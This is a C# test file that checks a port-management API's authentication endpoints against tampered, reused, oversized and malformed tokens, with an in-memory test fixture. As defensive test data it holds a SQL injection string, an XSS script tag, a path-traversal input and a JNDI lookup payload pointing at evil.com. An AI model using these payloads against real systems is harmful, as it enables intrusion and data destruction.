using System.Net;
using System.Net.Http.Json;
using Application.Auth;
using Domain.Auth;
using Infrastructure;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.AspNetCore.TestHost;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;

namespace WebApi.Tests.Auth;

/// <summary>
/// Testes de segurança e edge cases para autenticação
/// User Story 3.2.1: Authentication & Authorization using external IAM provider
/// 
/// Security and edge case tests for authentication functionality
/// Ensures the system handles malicious or edge case scenarios correctly
/// </summary>
[Collection("Sequential")]
public class AuthenticationSecurityTests : IClassFixture<AuthenticationSecurityTestsFixture>
{
    private readonly HttpClient _client;
    private readonly AuthenticationSecurityTestsFixture _fixture;

    public AuthenticationSecurityTests(AuthenticationSecurityTestsFixture fixture)
    {
        _fixture = fixture;
        _client = fixture.Client;
    }

    #region Security Tests

    /// <summary>
    /// Testa que tokens manipulados são rejeitados
    /// Critério de Aceitação: Segurança - validação de integridade de tokens
    /// </summary>
    [Fact]
    public async Task RefreshToken_WithManipulatedToken_ReturnsUnauthorized()
    {
        // Arrange
        var manipulatedToken = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.manipulated.signature";
        var request = new RefreshTokenRequestDto(manipulatedToken);

        // Act
        var response = await _client.PostAsJsonAsync("/api/auth/refresh", request);

        // Assert
        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
    }

    /// <summary>
    /// Testa que o mesmo refresh token não pode ser usado duas vezes
    /// Critério de Aceitação: Segurança - tokens de uso único
    /// </summary>
    [Fact]
    public async Task RefreshToken_UsedTwice_SecondAttemptFails()
    {
        var (_, refreshToken) = await _fixture.CreateAuthenticatedUserAsync("single.use@example.com", "Single Use Test");
        var first = await _client.PostAsJsonAsync("/api/auth/refresh", new RefreshTokenRequestDto(refreshToken));
        Assert.Equal(HttpStatusCode.OK, first.StatusCode);
        var second = await _client.PostAsJsonAsync("/api/auth/refresh", new RefreshTokenRequestDto(refreshToken));
        Assert.Equal(HttpStatusCode.Unauthorized, second.StatusCode);
    }

    /// <summary>
    /// Testa proteção contra SQL injection em email
    /// Critério de Aceitação: Segurança - proteção contra injeção
    /// </summary>
    [Fact]
    public async Task Authentication_WithSQLInjectionAttempt_HandledSafely()
    {
        // Arrange - SQL injection attempt in refresh token
        var maliciousToken = "'; DROP TABLE Users; --";
        var request = new RefreshTokenRequestDto(maliciousToken);

        // Act
        var response = await _client.PostAsJsonAsync("/api/auth/refresh", request);

        // Assert - Should be handled as invalid token, not cause SQL error
        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);

        // Verify database integrity - Users table should still exist
        var usersExist = await _fixture.VerifyUsersTableExists();
        Assert.True(usersExist, "Users table should not be affected by SQL injection");
    }

    /// <summary>
    /// Testa que tokens excessivamente longos são rejeitados
    /// Critério de Aceitação: Segurança - proteção contra ataques de buffer
    /// </summary>
    [Fact]
    public async Task RefreshToken_WithExcessivelyLongToken_ReturnsUnauthorized()
    {
        // Arrange - Create a very long token (10KB)
        var longToken = new string('A', 10240);
        var request = new RefreshTokenRequestDto(longToken);

        // Act
        var response = await _client.PostAsJsonAsync("/api/auth/refresh", request);

        // Assert
        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
    }

    /// <summary>
    /// Testa que caracteres especiais em tokens são tratados corretamente
    /// Critério de Aceitação: Segurança - tratamento de input malicioso
    /// </summary>
    [Theory]
    [InlineData("<script>alert('xss')</script>")]
    [InlineData("../../../etc/passwd")]
    [InlineData("%00null-byte")]
    [InlineData("${jndi:ldap://evil.com/a}")]
    public async Task RefreshToken_WithMaliciousCharacters_HandledSafely(string maliciousContent)
    {
        // Arrange
        var request = new RefreshTokenRequestDto(maliciousContent);

        // Act
        var response = await _client.PostAsJsonAsync("/api/auth/refresh", request);

        // Assert
        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
    }

    /// <summary>
    /// Testa rate limiting básico - múltiplas tentativas de refresh
    /// Critério de Aceitação: Segurança - proteção contra brute force
    /// </summary>
    [Fact]
    public async Task RefreshToken_MultipleFailedAttempts_AllRejected()
    {
        // Arrange
        var invalidTokens = Enumerable.Range(1, 10)
            .Select(i => $"invalid-token-{i}")
            .ToList();

        // Act - Try multiple invalid tokens
        var responses = new List<HttpStatusCode>();
        foreach (var token in invalidTokens)
        {
            var request = new RefreshTokenRequestDto(token);
            var response = await _client.PostAsJsonAsync("/api/auth/refresh", request);
            responses.Add(response.StatusCode);
        }

        // Assert - All should be unauthorized
        Assert.All(responses, statusCode => Assert.Equal(HttpStatusCode.Unauthorized, statusCode));
    }

    /// <summary>
    /// Testa que tokens de outros utilizadores não podem ser usados
    /// Critério de Aceitação: Segurança - isolamento entre utilizadores
    /// </summary>
    [Fact]
    public async Task GetCurrentUser_WithAnotherUsersToken_ReturnsCorrectUser()
    {
        var (user1Id, refresh1) = await _fixture.CreateAuthenticatedUserAsync("user1@example.com", "User 1", Role.LogisticsOperator);
        var (user2Id, refresh2) = await _fixture.CreateAuthenticatedUserAsync("user2@example.com", "User 2", Role.Administrator);

        var resp1 = await _client.PostAsJsonAsync("/api/auth/refresh", new RefreshTokenRequestDto(refresh1));
        Assert.Equal(HttpStatusCode.OK, resp1.StatusCode);
        var auth1 = await resp1.Content.ReadFromJsonAsync<AuthResponseDto>();

        var client1 = _fixture.CreateClient();
        client1.DefaultRequestHeaders.Add("Authorization", $"Bearer {auth1!.AccessToken}");
        var me1 = await client1.GetAsync("/api/auth/me");
        Assert.Equal(HttpStatusCode.OK, me1.StatusCode);
        var u1 = await me1.Content.ReadFromJsonAsync<UserDto>();
        Assert.Equal("user1@example.com", u1!.Email);

        var resp2 = await _client.PostAsJsonAsync("/api/auth/refresh", new RefreshTokenRequestDto(refresh2));
        Assert.Equal(HttpStatusCode.OK, resp2.StatusCode);
        var auth2 = await resp2.Content.ReadFromJsonAsync<AuthResponseDto>();
        var client2 = _fixture.CreateClient();
        client2.DefaultRequestHeaders.Add("Authorization", $"Bearer {auth2!.AccessToken}");
        var me2 = await client2.GetAsync("/api/auth/me");
        Assert.Equal(HttpStatusCode.OK, me2.StatusCode);
        var u2 = await me2.Content.ReadFromJsonAsync<UserDto>();
        Assert.Equal("user2@example.com", u2!.Email);
        Assert.NotEqual(u1.Id, u2.Id);
    }

    /// <summary>
    /// Testa que utilizadores inativos não podem aceder ao sistema
    /// Critério de Aceitação: Apenas utilizadores ativos podem autenticar
    /// </summary>
    [Fact]
    public async Task GetCurrentUser_InactiveUser_ReturnsForbidden()
    {
        var (userId, refresh) = await _fixture.CreateAuthenticatedUserAsync("inactive@example.com", "Inactive User", Role.LogisticsOperator, isActive: true);
        var refreshResp = await _client.PostAsJsonAsync("/api/auth/refresh", new RefreshTokenRequestDto(refresh));
        Assert.Equal(HttpStatusCode.OK, refreshResp.StatusCode);
        var auth = await refreshResp.Content.ReadFromJsonAsync<AuthResponseDto>();
        await _fixture.DeactivateUserAsync(userId);
        var client = _fixture.CreateClient();
        client.DefaultRequestHeaders.Add("Authorization", $"Bearer {auth!.AccessToken}");
        var me = await client.GetAsync("/api/auth/me");
        Assert.Equal(HttpStatusCode.Forbidden, me.StatusCode);
    }

    /// <summary>
    /// Testa que tokens sem role NoPermission são tratados corretamente
    /// Critério de Aceitação: Novos utilizadores têm permissões restritas
    /// </summary>
    [Fact]
    public async Task GetCurrentUser_WithNoPermissionRole_ReturnsForbidden()
    {
        var (userId, _) = await _fixture.CreateAuthenticatedUserAsync(
            "nopermission@example.com",
            "No Permission User",
            Role.NoPermission
        );
        var accessToken = await _fixture.GenerateAccessTokenForUserAsync(userId, "nopermission@example.com", Role.NoPermission);
        var client = _fixture.CreateClient();
        client.DefaultRequestHeaders.Add("Authorization", $"Bearer {accessToken}");
        var response = await client.GetAsync("/api/auth/me");
        Assert.Equal(HttpStatusCode.Forbidden, response.StatusCode);
    }

    /// <summary>
    /// Testa logout com token inválido
    /// Critério de Aceitação: Logout deve ser robusto
    /// </summary>
    [Fact]
    public async Task Logout_WithInvalidToken_ReturnsOk()
    {
        var (userId, _) = await _fixture.CreateAuthenticatedUserAsync(
            "logout.invalid@example.com",
            "Logout Invalid",
            Role.LogisticsOperator
        );
        var accessToken = await _fixture.GenerateAccessTokenForUserAsync(userId, "logout.invalid@example.com", Role.LogisticsOperator);
        var client = _fixture.CreateClient();
        client.DefaultRequestHeaders.Add("Authorization", $"Bearer {accessToken}");
        var response = await client.PostAsJsonAsync("/api/auth/logout", new RefreshTokenRequestDto("some-invalid-refresh-token"));
        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
    }

    /// <summary>
    /// Testa que o endpoint de login com Google é público e acessível sem autorização
    /// Critério de Aceitação: Login Google deve ser um endpoint público
    /// </summary>
    [Fact]
    public async Task LoginGoogle_PublicEndpoint_AccessibleWithoutAuthorization()
    {
        // Act (no Authorization header)
        var response = await _client.GetAsync("/api/auth/login/google", HttpCompletionOption.ResponseHeadersRead);

        // Assert: Should NOT be 401; acceptable: 302 redirect, 200 (test env), 307 temporary redirect, or Location header present
        Assert.True(response.StatusCode != HttpStatusCode.Unauthorized,
            $"Expected non-401 for public login endpoint, got {response.StatusCode}");
    }

    /// <summary>
    /// Testa que headers HTTP malformados são tratados
    /// Critério de Aceitação: Robustez contra inputs malformados
    /// </summary>
    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    [InlineData("Bearer")]
    [InlineData("Bearer ")]
    public async Task ProtectedEndpoint_WithMalformedAuthHeader_ReturnsUnauthorized(string authHeader)
    {
        // Arrange
        var client = _fixture.CreateClient();
        if (!string.IsNullOrWhiteSpace(authHeader))
        {
            client.DefaultRequestHeaders.TryAddWithoutValidation("Authorization", authHeader);
        }

        // Act
        var response = await client.GetAsync("/api/auth/me");

        // Assert
        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
    }

    #endregion
}

/// <summary>
/// Fixture para testes de segurança
/// </summary>
public class AuthenticationSecurityTestsFixture : WebApplicationFactory<Program>, IAsyncLifetime
{
    public HttpClient Client { get; private set; } = null!;
    private IServiceScope? _scope;
    private readonly string _databaseName = $"AuthSecurityTestDb_{Guid.NewGuid()}";

    protected override void ConfigureWebHost(IWebHostBuilder builder)
    {
        builder.ConfigureAppConfiguration((_, configurationBuilder) =>
        {
            var pairs = new List<KeyValuePair<string, string?>>
            {
                new("Authentication:Jwt:SecretKey", "port-management-super-secret-jwt-key-minimum-32-characters-long-2024"),
                new("Authentication:Jwt:Issuer", "port-management-api"),
                new("Authentication:Jwt:Audience", "port-management-api"),
                new("Authentication:Jwt:ExpirationMinutes", "30"),
                new("Authentication:Jwt:RefreshTokenExpirationDays", "30"),
                new("Authentication:Google:ClientId", "test-google-client-id"),
                new("Authentication:Google:ClientSecret", "test-google-client-secret"),
                new("Authentication:ServiceAccount:Enabled", "false"),
                new("Authentication:ServiceAccount:ClientId", "service-client-id"),
                new("Authentication:ServiceAccount:ClientSecret", "service-client-secret"),
                new("Authentication:ServiceAccount:UserId", Guid.NewGuid().ToString()),
                new("Authentication:ServiceAccount:Email", "service@test.local"),
                new("Authentication:ServiceAccount:Role", "Administrator"),
                new("AppUrls:FrontendUrl", "http://localhost:5173")
            };
            configurationBuilder.AddInMemoryCollection(pairs);
        });

        builder.ConfigureTestServices(services =>
        {
            var efServicesToRemove = services
                .Where(d => d.ServiceType.Namespace != null &&
                            (d.ServiceType.Namespace.StartsWith("Microsoft.EntityFrameworkCore") ||
                             d.ServiceType == typeof(ApplicationDbContext)))
                .ToList();

            foreach (var service in efServicesToRemove)
            {
                services.Remove(service);
            }

            services.AddDbContext<ApplicationDbContext>(options =>
            {
                options.UseInMemoryDatabase(_databaseName);
            });
        });

        builder.UseEnvironment("Testing");
    }

    public async Task InitializeAsync()
    {
        Client = CreateClient(new WebApplicationFactoryClientOptions
        {
            AllowAutoRedirect = false
        });

        _scope = Services.CreateScope();
        var context = _scope.ServiceProvider.GetRequiredService<ApplicationDbContext>();
        await context.Database.EnsureCreatedAsync();
    }

    public new async Task DisposeAsync()
    {
        if (_scope != null)
        {
            var context = _scope.ServiceProvider.GetRequiredService<ApplicationDbContext>();
            await context.Database.EnsureDeletedAsync();
            _scope.Dispose();
        }
        Client.Dispose();
        await base.DisposeAsync();
    }

    public async Task<(string userId, string refreshToken)> CreateAuthenticatedUserAsync(
        string email,
        string name,
        Role role = Role.LogisticsOperator,
        bool isActive = true)
    {
        var context = _scope!.ServiceProvider.GetRequiredService<ApplicationDbContext>();
        
        var user = new User(new UserId(Guid.NewGuid()), email, name, role);
        if (!isActive)
        {
            user.Deactivate();
        }
        context.Users.Add(user);
        
        var credential = new UserCredential(
            UserCredentialId.Create(),
            user.Id,
            AuthProvider.Google,
            $"google-{Guid.NewGuid()}"
        );
        context.UserCredentials.Add(credential);
        
        var tokenService = _scope.ServiceProvider.GetRequiredService<ITokenService>();
        var refreshTokenString = tokenService.GenerateRefreshToken();
        var refreshToken = new RefreshToken(
            RefreshTokenId.Create(),
            user.Id,
            refreshTokenString,
            DateTime.UtcNow.AddDays(30)
        );
        context.RefreshTokens.Add(refreshToken);
        
        await context.SaveChangesAsync();
        
        return (user.Id.AsString(), refreshTokenString);
    }

    public async Task<bool> VerifyUsersTableExists()
    {
        try
        {
            var context = _scope!.ServiceProvider.GetRequiredService<ApplicationDbContext>();
            await context.Users.CountAsync();
            return true;
        }
        catch
        {
            return false;
        }
    }

    public async Task DeactivateUserAsync(string userId)
    {
        var context = _scope!.ServiceProvider.GetRequiredService<ApplicationDbContext>();
        var user = await context.Users.FirstOrDefaultAsync(u => u.Id.AsString() == userId);
        if (user != null)
        {
            user.Deactivate();
            await context.SaveChangesAsync();
        }
    }

    public async Task<string> GenerateAccessTokenForUserAsync(string userId, string email, Role role)
    {
        // Method no longer used by updated tests – keep for backward compatibility or remove later.
        var tokenService = Services.GetRequiredService<ITokenService>();
        return tokenService.GenerateAccessToken(userId, email, role);
    }
}
